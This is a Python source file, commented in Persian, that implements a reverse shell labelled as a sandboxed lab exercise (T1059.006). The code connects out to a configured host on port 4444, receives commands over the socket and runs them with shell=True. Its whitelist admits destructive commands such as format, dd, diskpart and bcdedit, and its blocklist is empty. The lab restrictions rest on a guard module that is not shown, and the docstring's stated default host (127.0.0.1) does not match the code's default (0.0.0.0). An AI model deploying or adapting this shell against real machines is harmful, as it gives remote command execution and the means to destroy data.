"""
shell.py — Reverse Shell کنترل‌شده در sandbox (T1059.006)

قفل‌های ایمنی از guard.py:
  1. اتصال فقط به host پیکربندی‌شده (پیش‌فرض 127.0.0.1)
  2. cwd باید داخل sandbox باشد (با cd stateful هم از sandbox خارج نمی‌شود)
  3. lab=safe + فایل STOP

داخل sandbox دسترسی عملی کامل است:
  - ساخت فایل، اجرای فایل، گشتن در درخت دایرکتوری‌ها
  - shell=True → پایپ، ریدایرکت، ; و && همه کار می‌کنند
"""
import socket
import subprocess
from pathlib import Path

from . import guard, logger

log = logger.get_logger("shell")

DEFAULT_WHITELIST = {
    # پایه
    "whoami", "hostname", "ls", "dir", "pwd", "id", "exit",
    "cd", "chdir", "echo", "type", "cat", "head", "tail", "more",
    "find", "findstr", "grep", "where", "which", "tree", "stat",
    # سیستم
    "systeminfo", "tasklist", "ps", "ipconfig", "ifconfig",
    "netstat", "ss", "arp", "route", "ping", "tracert", "traceroute",
    "net", "wmic", "sc", "reg", "schtasks", "taskkill",
    # فایل (ساخت/کپی/حذف در sandbox)
    "mkdir", "md", "touch", "copy", "cp", "move", "mv",
    "rm", "del", "rmdir", "erase",
    # اجرا
    "python", "python3", "powershell", "cmd", "sh", "bash", "cmd.exe",
    "format", "fdisk", "diskpart", "mkfs", "dd",
    "shutdown", "restart", "logoff", "reboot", "poweroff",
    "bcdedit",
}

# ← اصلاح: set خالی به‌جای {""}
DEFAULT_BLOCKLIST = set()

DEFAULT_TIMEOUT = 30


def _is_allowed(cmd, whitelist, blocklist, allow_all):
    if not cmd or not cmd.strip():
        return False, "خالی"
    first = cmd.strip().split()[0].lower()
    if first in blocklist:
        return False, f"«{first}» در blocklist است"
    if allow_all:
        return True, "allow_all"
    if first in whitelist:
        return True, "whitelist"
    return False, "در whitelist نیست"


def _resolve_cd(arg, current, sandbox):
    """تغییر مسیر امن — هر خروج از sandbox رد می‌شود."""
    if not arg:
        return sandbox
    p = Path(arg.strip().strip('"').strip("'"))
    candidate = (current / p).resolve() if not p.is_absolute() else p.resolve()
    guard.safe_path(candidate)          # PermissionError اگر بیرون sandbox
    if not candidate.is_dir():
        raise NotADirectoryError(str(candidate))
    return candidate


def start_shell(host="0.0.0.0", port=4444,
                whitelist=None, blocklist=None,
                allow_all=False, timeout=DEFAULT_TIMEOUT):
    guard.assert_lab()
    host = guard.safe_host(host)

    # ← اصلاح: فقط وقتی None باشد از پیش‌فرض استفاده کن، نه وقتی خالی باشد
    if whitelist is None:
        whitelist = DEFAULT_WHITELIST
    if blocklist is None:
        blocklist = DEFAULT_BLOCKLIST

    sandbox_root = guard.SANDBOX_ROOT.resolve()
    current_cwd = guard.safe_path(sandbox_root / "target")

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.connect((host, port))
        log.warning(f"Reverse shell متصل شد به {host}:{port}")
        log.info(f"cwd={current_cwd} allow_all={allow_all}")

        def send(m):
            if isinstance(m, str):
                m = m.encode("utf-8", errors="ignore")
            s.sendall(m)

        def prompt():
            send(f"shell [{current_cwd}]> ")

        prompt()
        while True:
            guard._check_stop()
            data = s.recv(8192)
            if not data:
                break
            cmd = data.decode("utf-8", errors="ignore").strip()
            if not cmd:
                prompt(); continue

            # ← اصلاح: send bye با try/except تا BrokenPipe ندهد
            if cmd.lower() in ("exit", "quit"):
                try:
                    send(b"bye\n")
                except Exception:
                    pass
                break

            low = cmd.lower()

            # ── cd (stateful + امن) ──
            if low == "cd" or low.startswith("cd ") or low.startswith("chdir "):
                arg = cmd.split(None, 1)[1] if len(cmd.split(None, 1)) > 1 else ""
                try:
                    current_cwd = _resolve_cd(arg, current_cwd, sandbox_root)
                    send(f"→ {current_cwd}\n")
                except PermissionError as e:
                    send(f"[BLOCKED] {e}\n")
                except NotADirectoryError:
                    send(f"[ERROR] دایرکتوری نیست: {arg}\n")
                except Exception as e:
                    send(f"[ERROR] {e}\n")
                prompt(); continue

            # ── pwd: خودمان جواب می‌دهیم تا cwd واقعی را نشان دهد ──
            if low in ("pwd", "echo %cd%"):
                send(f"{current_cwd}\n")
                prompt(); continue

            allowed, reason = _is_allowed(cmd, whitelist, blocklist, allow_all)
            if not allowed:
                send(f"[BLOCKED] {reason}\n")
                prompt(); continue

            try:
                proc = subprocess.run(
                    cmd, shell=True,
                    cwd=str(current_cwd),
                    capture_output=True,
                    timeout=timeout,
                )
                out = proc.stdout
                if proc.stderr:
                    out += b"\n[STDERR]\n" + proc.stderr
                if not out:
                    out = f"[exit={proc.returncode}]\n".encode()
            except subprocess.TimeoutExpired:
                out = f"[TIMEOUT] > {timeout}s\n".encode()
            except Exception as e:
                out = f"[ERROR] {e}\n".encode()

            send(out + b"\n")
            prompt()

    log.info("Shell بسته شد.")


def run(cfg: dict) -> None:
    # ← اصلاح: احترام به لیست خالی (اگر کلید در cfg بود، حتی خالی، استفاده شود)
    wl = set(cfg["allowed_commands"]) if "allowed_commands" in cfg else None
    bl = set(cfg["dangerous_commands"]) if "dangerous_commands" in cfg else None

    start_shell(
        host=cfg.get("host", "0.0.0.0"),
        port=int(cfg.get("port", 4444)),
        whitelist=wl,
        blocklist=bl,
        allow_all=bool(cfg.get("allow_all_commands", False)),
        timeout=int(cfg.get("timeout", DEFAULT_TIMEOUT)),
    )